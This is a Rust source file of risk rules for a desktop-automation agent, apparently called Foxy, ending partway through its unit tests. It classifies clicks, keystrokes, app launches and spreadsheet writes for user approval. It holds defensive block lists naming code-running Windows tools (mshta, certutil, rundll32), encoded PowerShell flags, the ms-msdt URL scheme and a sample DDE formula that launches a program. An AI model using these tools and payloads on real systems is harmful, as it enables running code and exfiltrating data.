//! Risk rules. Plain data plus small functions, so they are easy to read, test and extend.
//!
//! Levels: Safe < Notice < Approve < Blocked. Full access mode (`FOXY_FULL_ACCESS=1`) runs Approve actions without
//! asking, so anything that must never happen has to be Blocked here.

use foxy_core::{Element, Risk, Scene};

mod links;

/// The guard's decision about one action.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Verdict {
    pub risk: Risk,
    pub reason: String,
}

impl Verdict {
    fn safe() -> Self {
        Verdict { risk: Risk::Safe, reason: String::new() }
    }
    fn new(risk: Risk, reason: impl Into<String>) -> Self {
        Verdict { risk, reason: reason.into() }
    }
}

/// Words on a button or menu item that commit something the user may not be able to undo.
///
/// Choices against everyday false positives:
/// - "effacer" is not here: French Calculator's "Effacer" / "Effacer l'entrée" are Clear / CE. "supprimer" and
///   "effacer définitivement" cover deleting in French.
/// - Bare "format" / "formater" are not here: they match Notepad's and Word's "Format" menu. Formatting a drive goes
///   through Explorer's "Format..." / "Formater..." item, which is listed with its dots.
/// - "reset", "replace", "order" and "arrêter" stay although they also match harmless things ("Reset zoom", Notepad's
///   Replace, "Sort order", a stopwatch's Arrêter): they also name factory resets, file overwrites, purchases and
///   shutdown, and a needless question is cheaper than a missed one.
/// - Curly apostrophes are folded to straight ones before matching, so "Don’t save" matches "don't save".
const COMMIT_WORDS: &[&str] = &[
    "send", "pay", "buy", "purchase", "order", "checkout", "check out", "place order", "delete", "remove",
    "erase", "wipe", "uninstall", "install", "format...", "format…", "quick format", "format disk", "format drive",
    "submit", "publish", "post", "transfer", "withdraw", "sign out", "log out", "logout", "sign off", "confirm",
    "approve", "accept", "agree", "reset", "factory", "empty recycle bin", "empty trash", "permanently", "discard",
    "don't save", "do not save", "overwrite", "replace", "unsubscribe", "deactivate", "close account", "shut down",
    "shutdown", "restart", "reboot",
    // French, for Kira's French Windows.
    "envoyer", "payer", "acheter", "commander", "passer la commande", "valider", "supprimer",
    "effacer définitivement", "vider la corbeille", "désinstaller", "installer", "formater...", "formater…",
    "soumettre", "publier", "transférer", "se déconnecter", "déconnexion", "confirmer", "accepter", "se désabonner",
    "réinitialiser", "ne pas enregistrer", "remplacer", "arrêter", "redémarrer",
];

/// Roles that commit an action when clicked.
const CLICKABLE: &[&str] = &["button", "menuitem", "link", "splitbutton", "listitem", "dataitem", "treeitem"];

/// Roles that are often clickable in practice (web pages and custom UIs draw buttons as text, images or groups;
/// "ocrtext" is text found only in pixels). Flagged only when the name is short, so a paragraph that mentions
/// "delete" is not a button.
const LABEL_ROLES: &[&str] = &["text", "custom", "image", "group", "pane", "ocrtext"];
const LABEL_MAX_CHARS: usize = 40;

/// Program stems (file name without extension, lowercase) that are risky to start on the user's behalf.
const RISKY_APPS: &[&str] = &[
    "regedit", "cmd", "powershell", "powershell_ise", "pwsh", "wt", "windowsterminal", "conhost", "diskpart",
    "format", "bcdedit", "gpedit", "secpol", "mmc", "taskschd", "netsh", "reg", "sc", "wmic", "msconfig",
    // Script hosts and living-off-the-land binaries that run arbitrary code.
    "mshta", "rundll32", "regsvr32", "wscript", "cscript", "msiexec", "wsl", "bash", "certutil", "bitsadmin",
    "schtasks", "forfiles", "runas", "msdt",
    // Tools that change permissions, delete data, or stop the PC.
    "takeown", "icacls", "vssadmin", "cipher", "shutdown", "net", "net1", "fsutil", "wbadmin", "manage-bde",
    "taskkill", "systemreset", "sysprep", "netplwiz", "diskmgmt", "compmgmt", "lusrmgr",
    // Package managers install and run software.
    "winget",
];

/// Display names the Start-menu fallback of `launch` would find and run ("Command Prompt" -> cmd.exe).
const RISKY_APP_NAMES: &[&str] = &[
    "command prompt", "invite de commandes", "powershell", "windows terminal", "registry editor",
    "éditeur du registre", "editeur du registre", "task scheduler", "planificateur de tâches", "disk management",
    "gestion des disques", "group policy", "stratégie de groupe", "computer management", "gestion de l'ordinateur",
    "reset this pc", "réinitialiser ce pc",
];

/// Extensions that run code (or install) when opened.
const RISKY_EXTENSIONS: &[&str] = &[
    "bat", "cmd", "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "hta", "reg", "msi", "msp", "scr",
];

/// Arguments that make a program run a command line given inline (cmd /c, powershell -Command, -EncodedCommand…).
fn is_inline_command_arg(arg: &str) -> bool {
    let a = arg.to_lowercase();
    let a = a.split(':').next().unwrap_or_default();
    if matches!(a, "/c" | "/k" | "-ec") {
        return true;
    }
    // PowerShell accepts any prefix of -Command and -EncodedCommand ("-c", "-com", "-e", "-enc"…).
    let Some(flag) = a.strip_prefix("--").or_else(|| a.strip_prefix('-')) else {
        return false;
    };
    !flag.is_empty() && ("command".starts_with(flag) || "encodedcommand".starts_with(flag))
}

/// URL schemes whose handlers have been used to run code (Follina's ms-msdt, search-ms…).
const RISKY_SCHEMES: &[&str] = &["ms-msdt", "search-ms", "search", "ms-officecmd", "ms-appinstaller"];

/// Window classes of terminals, where Enter runs a command.
const TERMINAL_CLASSES: &[&str] = &["ConsoleWindowClass", "CASCADIA_HOSTING_WINDOW_CLASS", "mintty", "PuTTY"];

/// Apps where Foxy must never type secrets or approve on its own (password managers, security tools, Windows'
/// credential prompts). Matched as substrings of the lowercase process name.
const SENSITIVE_PROCESSES: &[&str] = &[
    "1password", "bitwarden", "keepass", "lastpass", "dashlane", "enpass", "nordpass", "roboform", "keeperpassword",
    "protonpass", "proton pass", "securityhealth", "sechealthui", "credentialuibroker", "consent.exe",
];

/// Apps without irreversible actions, where commit-word and Delete rules only cause false alarms.
const CALM_PROCESSES: &[&str] = &["calculatorapp", "calculator", "calc"];

/// Processes of the Start menu and Windows Search, where typing a name and Enter starts it.
const START_PROCESSES: &[&str] = &["searchhost", "startmenuexperiencehost", "searchapp", "searchui"];

/// Keys that only move the focus or caret, harmless even in a password manager.
const NAVIGATION_KEYS: &[&str] = &["tab", "esc", "up", "down", "left", "right", "home", "end", "pageup", "pagedown"];
const MODIFIERS: &[&str] = &["ctrl", "alt", "shift", "win"];

fn has_word(text: &str, words: &[&str]) -> Option<String> {
    let t = text.to_lowercase().replace(['\u{2019}', '\u{2018}'], "'");
    words
        .iter()
        .find(|w| {
            // Match whole words, so "Postpone" doesn't match "post" and "Sender" doesn't match "send".
            t.match_indices(*w).any(|(i, _)| {
                let before = t[..i].chars().next_back();
                let after = t[i + w.len()..].chars().next();
                !before.is_some_and(char::is_alphanumeric) && !after.is_some_and(char::is_alphanumeric)
            })
        })
        .map(|w| w.to_string())
}

/// Lowercase file name without folders or extension: "C:/Windows/System32/CMD.EXE" -> "cmd".
fn file_stem(token: &str) -> String {
    let name = file_name(token);
    match name.rfind('.') {
        Some(i) if i > 0 => name[..i].to_string(),
        _ => name,
    }
}

/// Lowercase file name without folders. Windows ignores trailing dots and spaces ("cmd." is cmd).
fn file_name(token: &str) -> String {
    let t = token.trim().trim_matches('"').replace('/', "\\").to_lowercase();
    let t = t.trim_end_matches(['.', ' ']);
    t.rsplit(['\\', ':']).next().unwrap_or_default().to_string()
}

/// Lowercase extension of the file name, without the dot ("" if none).
fn extension(token: &str) -> String {
    let name = file_name(token);
    match name.rfind('.') {
        Some(i) if i > 0 => name[i + 1..].to_string(),
        _ => String::new(),
    }
}

fn process_stem(scene: &Scene) -> String {
    file_stem(&scene.process)
}

fn is_terminal(scene: &Scene) -> bool {
    TERMINAL_CLASSES.iter().any(|c| scene.window_class.eq_ignore_ascii_case(c))
        || ["cmd", "powershell", "pwsh", "windowsterminal", "wt"].contains(&process_stem(scene).as_str())
}

/// Roles where keys edit text, so Delete and Backspace only remove characters.
const TEXT_ROLES: &[&str] = &["edit", "document", "combobox", "spinner"];

fn focused(scene: &Scene) -> Option<&Element> {
    scene.elements.iter().find(|e| e.focused)
}

/// True when the focused element is a text field or document (and we are not in a file manager list).
fn editing_text(scene: &Scene) -> bool {
    focused(scene).is_some_and(|e| TEXT_ROLES.contains(&e.role.as_str()))
}

fn is_sensitive(scene: &Scene) -> bool {
    let p = scene.process.to_lowercase();
    SENSITIVE_PROCESSES.iter().any(|s| p.contains(s))
}

fn is_calm(scene: &Scene) -> bool {
    CALM_PROCESSES.contains(&process_stem(scene).as_str())
}

/// Where typing a command and pressing Enter runs it: the Run dialog, Start/Search, or Explorer's address bar.
/// `field` is the element being typed into, when known (else the focused element is used).
fn launcher(scene: &Scene, field: Option<&Element>) -> Option<&'static str> {
    let title = scene.window_title.trim();
    if scene.window_class == "#32770" && ["run", "exécuter", "executer"].contains(&title.to_lowercase().as_str()) {
        return Some("the Run dialog");
    }
    let process = process_stem(scene);
    if START_PROCESSES.contains(&process.as_str()) {
        return Some("Start search");
    }
    if process == "explorer"
        && let Some(e) = field.or_else(|| focused(scene))
        && ["edit", "combobox"].contains(&e.role.as_str())
    {
        let name = e.name.to_lowercase();
        if name.contains("address") || name.contains("adresse") {
            return Some("the Explorer address bar");
        }
    }
    None
}

/// True when `line`, run from a launcher, would start a command line, script or system tool.
fn command_like(line: &str) -> bool {
    !line.trim().is_empty() && classify_launch(line).risk >= Risk::Approve
}

/// `\n` and a lone `\r` both press Enter when typed.
fn presses_enter(text: &str) -> bool {
    text.contains(['\n', '\r'])
}

/// Clicking an element (or raw coordinates when `target` is None).
pub fn classify_click(target: Option<&Element>, scene: &Scene) -> Verdict {
    let Some(e) = target else {
        return Verdict::new(Risk::Notice, "click at raw coordinates");
    };
    if is_sensitive(scene) {
        return Verdict::new(Risk::Approve, format!("clicking inside {}, a security app", scene.process));
    }
    if is_calm(scene) {
        return Verdict::safe();
    }
    if let Some(why) = links::concern(e, scene) {
        return Verdict::new(Risk::Approve, why);
    }
    let role = e.role.as_str();
    let label = LABEL_ROLES.contains(&role) && e.name.trim().chars().count() <= LABEL_MAX_CHARS;
    if (CLICKABLE.contains(&role) || label)
        && let Some(w) = has_word(&e.name, COMMIT_WORDS)
    {
        return Verdict::new(Risk::Approve, format!("\"{}\" looks like it commits something (\"{w}\")", e.name));
    }
    Verdict::safe()
}

/// Dragging from one element (or point) to another. Drops onto the Recycle Bin delete; drags inside security apps
/// ask, like clicks there; anything else is worth a notice (it moves or copies things).
pub fn classify_drag(from: Option<&Element>, to: Option<&Element>, scene: &Scene) -> Verdict {
    if is_sensitive(scene) {
        return Verdict::new(Risk::Approve, format!("dragging inside {}, a security app", scene.process));
    }
    if let Some(bin) = to.filter(|e| has_word(&e.name, &["recycle bin", "corbeille"]).is_some()) {
        return Verdict::new(Risk::Approve, format!("dropping onto \"{}\" deletes", bin.name));
    }
    let what = from.map_or("something".to_string(), |e| format!("\"{}\"", foxy_core::clip(&e.name, 40)));
    Verdict::new(Risk::Notice, format!("drag {what}"))
}

/// Drawing strokes (or pasting a picture) on a canvas: it only adds ink, so a notice, unless the window is a
/// security app.
pub fn classify_draw(scene: &Scene) -> Verdict {
    if is_sensitive(scene) {
        return Verdict::new(Risk::Approve, format!("drawing inside {}, a security app", scene.process));
    }
    Verdict::new(Risk::Notice, "draw on the canvas")
}

/// Attaching files from this PC to a web page's file input: the files leave the PC, so it is always the user's
/// call, whatever the page or the model says.
pub fn classify_upload(files: usize, site: &str) -> Verdict {
    Verdict::new(Risk::Approve, format!("sending {files} file(s) from this PC to {site}"))
}

/// Hovering the pointer (tooltips, hover menus) and showing marks in Guide mode change nothing.
pub fn classify_hover() -> Verdict {
    Verdict::safe()
}

/// Reading the clipboard (it may hold something private the user copied, which then goes to the model) or
/// replacing it (the user's copy is lost).
pub fn classify_clipboard(write: Option<&str>) -> Verdict {
    match write {
        None => Verdict::new(Risk::Notice, "read the clipboard (it goes to the model)"),
        Some(text) if looks_secret(text) => Verdict::new(Risk::Approve, "put what looks like a password or key on the clipboard"),
        Some(_) => Verdict::new(Risk::Notice, "replace the clipboard"),
    }
}

/// Moving, resizing, snapping, minimising or maximising a window: harmless and undoable.
pub fn classify_window() -> Verdict {
    Verdict::safe()
}

/// Text shaped like a secret: one long word mixing letters and digits, or a known key prefix.
fn looks_secret(text: &str) -> bool {
    let t = text.trim();
    let prefixes = ["sk-", "sk_", "ghp_", "gho_", "xox", "AKIA", "AIza", "-----BEGIN"];
    if prefixes.iter().any(|p| t.starts_with(p)) {
        return true;
    }
    !t.contains(char::is_whitespace)
        && t.chars().count() >= 24
        && t.chars().any(|c| c.is_ascii_digit())
        && t.chars().any(|c| c.is_ascii_alphabetic())
}

/// Typing `text`, into `target` if known.
pub fn classify_type(text: &str, target: Option<&Element>, scene: &Scene) -> Verdict {
    // Security apps first: a password field there is still a hard no, not a question.
    if is_sensitive(scene) {
        return Verdict::new(Risk::Blocked, format!("Foxy never types into {}", scene.process));
    }
    if target.is_some_and(|e| e.password) || scene.elements.iter().any(|e| e.focused && e.password) {
        return Verdict::new(Risk::Approve, "typing into a password field");
    }
    if presses_enter(text) {
        if is_terminal(scene) {
            return Verdict::new(Risk::Approve, "running a command in a terminal");
        }
        if let Some(place) = launcher(scene, target) {
            // Every line followed by Enter is run; the first one may also be appended to what the field holds.
            let field = target.or_else(|| focused(scene)).and_then(|e| e.value.as_deref()).unwrap_or_default();
            let lines: Vec<&str> = text.split(['\r', '\n']).collect();
            let entered = &lines[..lines.len() - 1];
            let appended = format!("{field}{}", lines[0]);
            if let Some(cmd) = entered.iter().copied().chain([appended.as_str()]).find(|l| command_like(l)) {
                return Verdict::new(Risk::Approve, format!("running \"{}\" from {place}", cmd.trim()));
            }
        }
    }
    if looks_like_card_number(text) {
        return Verdict::new(Risk::Approve, "typing what looks like a card number");
    }
    Verdict::new(Risk::Notice, "")
}

/// Setting `target`'s value directly through UI Automation (a slider's level or a field's whole text). Unlike typing
/// it never presses Enter, so it can't run or submit anything by itself.
pub fn classify_set_value(value: &str, target: &Element, scene: &Scene) -> Verdict {
    if is_sensitive(scene) {
        return Verdict::new(Risk::Blocked, format!("Foxy never changes values in {}", scene.process));
    }
    if target.password {
        return Verdict::new(Risk::Approve, "setting a password field");
    }
    if looks_like_card_number(value) {
        return Verdict::new(Risk::Approve, "entering what looks like a card number");
    }
    Verdict::new(Risk::Notice, "")
}

/// Pressing a key combination such as "ctrl+s" or "enter", or a space-separated sequence such as "ctrl+a delete".
/// Each combo is classified on its own and the riskiest wins.
pub fn classify_keys(combo: &str, scene: &Scene) -> Verdict {
    combo
        .split_whitespace()
        .map(|c| classify_combo(&combo_keys(c), scene))
        .reduce(|a, b| if b.risk > a.risk { b } else { a })
        .unwrap_or_else(Verdict::safe)
}

/// Splits one combo into canonical key names, accepting every spelling foxy-hands accepts ("lwin", "rctrl",
/// "return", "del"…). A literal plus is "plus", or the last key: "ctrl++".
fn combo_keys(combo: &str) -> Vec<String> {
    let lower = combo.to_lowercase();
    let (rest, plus) = if lower == "+" {
        ("", true)
    } else if let Some(head) = lower.strip_suffix("++") {
        (head, true)
    } else {
        (lower.as_str(), false)
    };
    let mut keys: Vec<String> = Vec::new();
    for name in rest.split('+').filter(|n| !n.is_empty()) {
        match canonical_key(name) {
            Some(canonical) => keys.extend(canonical.iter().map(|k| k.to_string())),
            None => keys.push(name.to_string()),
        }
    }
    if plus {
        keys.push("+".into());
    }
    keys
}

/// The canonical name(s) of a key that has several spellings; None for names that have only one (letters,
/// digits, punctuation, "tab", "f5"…).
fn canonical_key(name: &str) -> Option<&'static [&'static str]> {
    Some(match name {
        "win" | "windows" | "super" | "meta" | "cmd" | "lwin" | "rwin" => &["win"],
        "ctrl" | "control" | "lctrl" | "rctrl" => &["ctrl"],
        "alt" | "lalt" => &["alt"],
        // Right Alt is AltGr on French AZERTY and most European layouts, which Windows treats as Ctrl+Alt.
        "ralt" | "altgr" => &["ctrl", "alt"],
        "shift" | "lshift" | "rshift" => &["shift"],
        "delete" | "del" => &["delete"],
        "enter" | "return" => &["enter"],
        "esc" | "escape" => &["esc"],
        "space" | "spacebar" => &["space"],
        "backspace" | "back" | "bksp" => &["backspace"],
        "insert" | "ins" => &["insert"],
        "pageup" | "pgup" => &["pageup"],
        "pagedown" | "pgdn" => &["pagedown"],
        // In foxy-hands "menu" is the context-menu key (VK_APPS), not Alt (VK_MENU).
        "apps" | "menu" | "contextmenu" => &["apps"],
        "plus" => &["+"],
        "minus" => &["-"],
        _ => return None,
    })
}

/// A key that types a character: letters, digits, punctuation (single characters after canonicalisation).
fn is_char_key(k: &str) -> bool {
    k.chars().count() == 1
}

/// True when the combo can put characters into a field: plain or shifted characters and space, AltGr characters
/// (Ctrl+Alt), or a paste (Ctrl+V, Ctrl+Shift+V, Shift+Insert, Win+V clipboard history).
fn enters_chars(keys: &[String]) -> bool {
    let has = |k: &str| keys.iter().any(|x| x == k);
    let (ctrl, alt, win) = (has("ctrl"), has("alt"), has("win"));
    if ((ctrl || win) && has("v")) || (has("shift") && has("insert")) {
        return true;
    }
    !win && ctrl == alt && keys.iter().any(|k| is_char_key(k) || k == "space")
}

/// True when the combo only moves focus or the caret (Tab, Esc, arrows, Home/End, page keys, with modifiers).
fn only_navigation(keys: &[String]) -> bool {
    keys.iter().all(|k| MODIFIERS.contains(&k.as_str()) || NAVIGATION_KEYS.contains(&k.as_str()))
}

fn classify_combo(keys: &[String], scene: &Scene) -> Verdict {
    let has = |k: &str| keys.iter().any(|x| x == k);
    // Blocked combinations first, so nothing below can downgrade them.
    if has("win") && has("l") {
        return Verdict::new(Risk::Blocked, "Foxy doesn't lock the PC with keys");
    }
    if has("ctrl") && has("alt") && has("delete") {
        return Verdict::new(Risk::Blocked, "Ctrl+Alt+Delete is not sent by keys");
    }
    if is_sensitive(scene) {
        if enters_chars(keys) {
            return Verdict::new(Risk::Blocked, format!("Foxy never types into {}", scene.process));
        }
        if !only_navigation(keys) {
            return Verdict::new(Risk::Approve, format!("pressing keys inside {}, a security app", scene.process));
        }
    }
    if enters_chars(keys) && scene.elements.iter().any(|e| e.focused && e.password) {
        return Verdict::new(Risk::Approve, "typing into a password field");
    }
    if has("delete") {
        if has("shift") {
            return Verdict::new(Risk::Approve, "permanent delete (Shift+Delete)");
        }
        // Delete while editing text only removes characters; on a file, mail or list item it removes the item.
        // In Calculator it is CE.
        if !editing_text(scene) && !is_calm(scene) {
            return Verdict::new(Risk::Approve, "Delete removes the selected item");
        }
    }
    if has("ctrl") && has("enter") {
        return Verdict::new(Risk::Approve, "Ctrl+Enter usually sends");
    }
    // Classic Outlook is OUTLOOK.EXE, the new one olk.exe.
    if has("alt") && has("s") && (scene.process.to_lowercase().contains("outlook") || process_stem(scene) == "olk") {
        return Verdict::new(Risk::Approve, "Alt+S sends mail in Outlook");
    }
    if has("enter") {
        if is_terminal(scene) {
            return Verdict::new(Risk::Approve, "Enter runs the command in a terminal");
        }
        if let Some(place) = launcher(scene, None)
            && let Some(e) = focused(scene)
            && ["edit", "combobox"].contains(&e.role.as_str())
            && let Some(v) = e.value.as_deref().filter(|v| command_like(v))
        {
            return Verdict::new(Risk::Approve, format!("Enter runs \"{}\" from {place}", v.trim()));
        }
        // Enter on a focused link follows it, like a click.
        if let Some(e) = focused(scene)
            && let Some(why) = links::concern(e, scene)
        {
            return Verdict::new(Risk::Approve, format!("Enter follows a link: {why}"));
        }
        if !is_calm(scene)
            && let Some(e) = focused(scene)
            && CLICKABLE.contains(&e.role.as_str())
            && let Some(w) = has_word(&e.name, COMMIT_WORDS)
        {
            return Verdict::new(Risk::Approve, format!("Enter on \"{}\" (\"{w}\")", e.name));
        }
    }
    Verdict::safe()
}

/// Opening an app, file or URL by name, the way `foxy_hands::launch` does: `%VARS%` expanded, then the whole
/// string as a path, else the first (possibly quoted) token as the program and the rest as arguments, else a
/// Start-menu search for the name.
pub fn classify_launch(name: &str) -> Verdict {
    let expanded = expand_vars(name.trim());
    let n = expanded.trim();
    if n.is_empty() {
        return Verdict::new(Risk::Notice, "");
    }
    if let Some(scheme) = url_scheme(n) {
        if RISKY_SCHEMES.contains(&scheme.as_str()) {
            return Verdict::new(Risk::Approve, format!("opening a {scheme}: link, which can run programs"));
        }
        if let Some(why) = links::launch_concern(n) {
            return Verdict::new(Risk::Approve, why);
        }
        // file: URLs open the file, so they are judged as paths below; other links open in their handler.
        if scheme != "file" {
            return Verdict::new(Risk::Notice, "");
        }
    }
    let lower = n.to_lowercase();
    // "Terminal" alone is matched exactly, so names that merely contain the word are not flagged.
    let display =
        RISKY_APP_NAMES.iter().copied().find(|a| lower.contains(a)).or((lower == "terminal").then_some("terminal"));
    if let Some(app) = display {
        return Verdict::new(Risk::Approve, format!("opening {name}, a system tool (\"{app}\")"));
    }
    let (program, args) = split_program(n);
    // The whole string is tried as a path first ("C:\Program Files\Git\bin\bash.exe" needs no quotes when it
    // exists), so it is judged as a program too.
    for candidate in [program, n] {
        let stem = file_stem(candidate);
        if RISKY_APPS.contains(&stem.as_str()) {
            return Verdict::new(Risk::Approve, format!("opening {name}, a system tool ({stem})"));
        }
        let ext = extension(candidate);
        if RISKY_EXTENSIONS.contains(&ext.as_str()) {
            return Verdict::new(Risk::Approve, format!("running the script or installer {name} (.{ext})"));
        }
    }
    let lower_program = program.to_lowercase().replace('/', "\\");
    if let Some(ext) = RISKY_EXTENSIONS.iter().find(|e| contains_extension(&lower_program, e)) {
        return Verdict::new(Risk::Approve, format!("running the script or installer {name} (.{ext})"));
    }
    let ext = extension(program);
    if ext == "lnk" && !args.is_empty() {
        return Verdict::new(Risk::Approve, format!("running the shortcut {program} with arguments"));
    }
    if matches!(ext.as_str(), "" | "exe" | "com") && args.split_whitespace().any(is_inline_command_arg) {
        return Verdict::new(Risk::Approve, format!("{program} is given a command line to run"));
    }
    if file_stem(program) == "control" && args.to_lowercase().contains("userpasswords") {
        return Verdict::new(Risk::Approve, "opening the user accounts and passwords panel");
    }
    Verdict::new(Risk::Notice, "")
}

/// True when `token` holds ".ext" followed by the end or a non-alphanumeric character ("run.bat", "x.bat:stream").
fn contains_extension(token: &str, ext: &str) -> bool {
    let dotted = format!(".{ext}");
    token.match_indices(&dotted).any(|(i, _)| !token[i + dotted.len()..].starts_with(|c: char| c.is_alphanumeric()))
}

/// The lowercase scheme of "https://…", "ms-settings:display"; None for paths ("C:\" has a 1-letter scheme).
fn url_scheme(s: &str) -> Option<String> {
    let (scheme, _) = s.split_once(':')?;
    let ok = scheme.len() >= 2
        && scheme.starts_with(|c: char| c.is_ascii_alphabetic())
        && scheme.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
    ok.then(|| scheme.to_ascii_lowercase())
}

/// "notepad C:\a.txt" -> ("notepad", "C:\a.txt"); a quoted program keeps its spaces; no arguments -> "".
fn split_program(s: &str) -> (&str, &str) {
    if let Some(rest) = s.strip_prefix('"') {
        return match rest.find('"') {
            Some(end) => (&rest[..end], rest[end + 1..].trim()),
            None => (rest, ""),
        };
    }
    match s.split_once(char::is_whitespace) {
        Some((program, args)) => (program, args.trim()),
        None => (s, ""),
    }
}

/// Expands `%VARS%` like Windows does; unknown variables stay as written. The few variables that name system
/// folders fall back to their usual values, so `%ComSpec%` is judged as cmd.exe even if the variable is missing.
fn expand_vars(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(start) = rest.find('%') {
        out.push_str(&rest[..start]);
        let after = &rest[start + 1..];
        let Some(end) = after.find('%') else {
            out.push_str(&rest[start..]);
            return out;
        };
        let var = &after[..end];
        match lookup_var(var) {
            Some(value) if !var.is_empty() => out.push_str(&value),
            _ => {
                out.push('%');
                out.push_str(var);
                out.push('%');
            }
        }
        rest = &after[end + 1..];
    }
    out.push_str(rest);
    out
}

fn lookup_var(var: &str) -> Option<String> {
    if let Ok(v) = std::env::var(var)
        && !v.is_empty()
    {
        return Some(v);
    }
    match var.to_ascii_lowercase().as_str() {
        "comspec" => Some(r"C:\Windows\System32\cmd.exe".into()),
        "systemroot" | "windir" => Some(r"C:\Windows".into()),
        "systemdrive" => Some("C:".into()),
        _ => None,
    }
}

/// One typed app action (Office automation or a file action from foxy-apps), described by plain facts so the guard
/// needs no knowledge of the apps themselves.
#[derive(Clone, Copy, Debug)]
pub struct AppAction<'a> {
    /// The tool name, e.g. "files_move", "excel_write".
    pub tool: &'a str,
    /// The tool's own risk hint: read = Safe, write = Notice, delete = Approve.
    pub hint: Risk,
    /// Full paths of the files and folders the action creates, changes or removes.
    pub paths: &'a [String],
    /// Text the action writes that could act by itself (Excel values and formulas).
    pub content: &'a str,
    /// It would replace existing data: a file, or non-empty cells.
    pub overwrites: bool,
}

/// Extensions of files that run code when opened, on top of the script and installer ones.
const PROGRAM_EXTENSIONS: &[&str] = &["exe", "com", "pif", "cpl", "lnk", "dll", "url"];

/// Folders whose content starts with Windows (lowercase).
const STARTUP_FOLDERS: &[&str] = &[r"\start menu\programs\startup", r"\menu démarrer\programmes\démarrage"];

/// Why a path must never be changed by an app action: Windows and program folders.
fn protected_path(path: &str) -> Option<&'static str> {
    let p = path.to_lowercase().replace('/', "\\");
    let windir = lookup_var("SystemRoot").unwrap_or_else(|| r"C:\Windows".into()).to_lowercase();
    if p == windir || p.starts_with(&format!("{windir}\\")) {
        return Some("a Windows system folder");
    }
    if p.contains(r":\program files") || p.contains(r":\programdata") {
        return Some("a program folder");
    }
    None
}

/// Spreadsheet content that reaches outside the workbook: DDE links run programs ("=cmd|' /c calc'!A1"), and a
/// few functions send data out or call code.
fn formula_concern(content: &str) -> Option<Verdict> {
    for line in content.lines().map(str::trim) {
        let lower = line.to_lowercase();
        let formula = lower.starts_with(['=', '+', '-', '@']);
        if formula && lower.contains('|') && lower.contains('!') {
            return Some(Verdict::new(Risk::Blocked, format!("\"{}\" is a DDE link that can run programs", foxy_core::clip(line, 60))));
        }
        if formula
            && let Some(f) = ["webservice(", "rtd(", "call(", "register.id(", "exec("].iter().find(|f| lower.contains(*f))
        {
            return Some(Verdict::new(
                Risk::Approve,
                format!("the formula \"{}\" uses {} (it can send data out or run code)", foxy_core::clip(line, 60), f.trim_end_matches('(').to_uppercase()),
            ));
        }
    }
    None
}

/// A typed app action (see [`AppAction`]). Sending mail and touching system folders are blocked; deletes (to the
/// Recycle Bin), overwrites, risky formulas, and new programs or Startup entries need approval; the rest follows the
/// tool's hint, capped at Notice.
pub fn classify_app_action(a: &AppAction) -> Verdict {
    let tool = a.tool.to_lowercase();
    if tool.contains("send") {
        return Verdict::new(Risk::Blocked, "mail is only sent from the draft window, with your OK");
    }
    if a.hint > Risk::Safe
        && let Some((path, why)) = a.paths.iter().find_map(|p| protected_path(p).map(|why| (p, why)))
    {
        return Verdict::new(Risk::Blocked, format!("{} would change {path}, {why}", a.tool));
    }
    if let Some(v) = formula_concern(a.content) {
        return v;
    }
    if a.hint >= Risk::Approve || tool.ends_with("delete") {
        let what = a.paths.first().map_or("it".to_string(), |p| p.clone());
        return Verdict::new(Risk::Approve, format!("{} moves {what} to the Recycle Bin", a.tool));
    }
    if a.overwrites {
        let what = a.paths.last().map_or("existing data".to_string(), |p| p.clone());
        return Verdict::new(Risk::Approve, format!("{} replaces {what}", a.tool));
    }
    if a.hint > Risk::Safe {
        for p in a.paths {
            let lower = p.to_lowercase().replace('/', "\\");
            if STARTUP_FOLDERS.iter().any(|s| lower.contains(s)) {
                return Verdict::new(Risk::Approve, format!("{p} is in the Startup folder: it would run at every sign-in"));
            }
            let ext = extension(p);
            if RISKY_EXTENSIONS.contains(&ext.as_str()) || PROGRAM_EXTENSIONS.contains(&ext.as_str()) {
                return Verdict::new(Risk::Approve, format!("{} creates or changes {p}, a program or script (.{ext})", a.tool));
            }
        }
    }
    if a.hint == Risk::Safe { Verdict::safe() } else { Verdict::new(Risk::Notice, "") }
}

/// Luhn check on 13–19 digits (spaces and dashes ignored).
fn looks_like_card_number(text: &str) -> bool {
    let digits: Vec<u32> = text.chars().filter(|c| !matches!(c, ' ' | '-')).map(|c| c.to_digit(10)).collect::<Option<_>>().unwrap_or_default();
    if !(13..=19).contains(&digits.len()) {
        return false;
    }
    let sum: u32 = digits
        .iter()
        .rev()
        .enumerate()
        .map(|(i, &d)| if i % 2 == 1 { let x = d * 2; if x > 9 { x - 9 } else { x } } else { d })
        .sum();
    sum.is_multiple_of(10)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn el(role: &str, name: &str) -> Element {
        Element { id: 1, role: role.into(), name: name.into(), enabled: true, ..Default::default() }
    }

    fn scene_with(process: &str, focused_el: Option<Element>) -> Scene {
        let mut s = Scene { process: process.into(), ..Default::default() };
        if let Some(mut e) = focused_el {
            e.focused = true;
            s.elements.push(e);
        }
        s
    }

    fn field(role: &str, name: &str, value: &str) -> Element {
        Element { value: Some(value.into()), ..el(role, name) }
    }

    fn run_dialog(title: &str) -> Scene {
        Scene { window_class: "#32770".into(), window_title: title.into(), process: "explorer.exe".into(), ..Default::default() }
    }

    #[test]
    fn commit_buttons_need_approval() {
        let s = Scene::default();
        for name in [
            "Send", "Pay now", "Delete", "Place order", "Envoyer", "Supprimer", "Don't save", "Don\u{2019}t save",
            "Format...", "Formater...", "Vider la corbeille", "Valider la commande", "Reset this PC",
        ] {
            assert_eq!(classify_click(Some(&el("button", name)), &s).risk, Risk::Approve, "{name}");
        }
    }

    #[test]
    fn harmless_buttons_are_safe() {
        let s = Scene::default();
        for name in ["Open", "Search", "Postpone", "Sender info", "Settings", "Next", "Format", "Clear", "CE"] {
            assert_eq!(classify_click(Some(&el("button", name)), &s).risk, Risk::Safe, "{name}");
        }
        assert_eq!(classify_click(Some(&el("menuitem", "Format")), &s).risk, Risk::Safe);
    }

    #[test]
    fn short_labels_with_commit_words_need_approval() {
        let s = Scene::default();
        for role in ["text", "custom", "image", "group", "pane"] {
            assert_eq!(classify_click(Some(&el(role, "Send")), &s).risk, Risk::Approve, "{role}");
            assert_eq!(classify_click(Some(&el(role, "Buy now")), &s).risk, Risk::Approve, "{role}");
            assert_eq!(classify_click(Some(&el(role, "Inbox")), &s).risk, Risk::Safe, "{role}");
        }
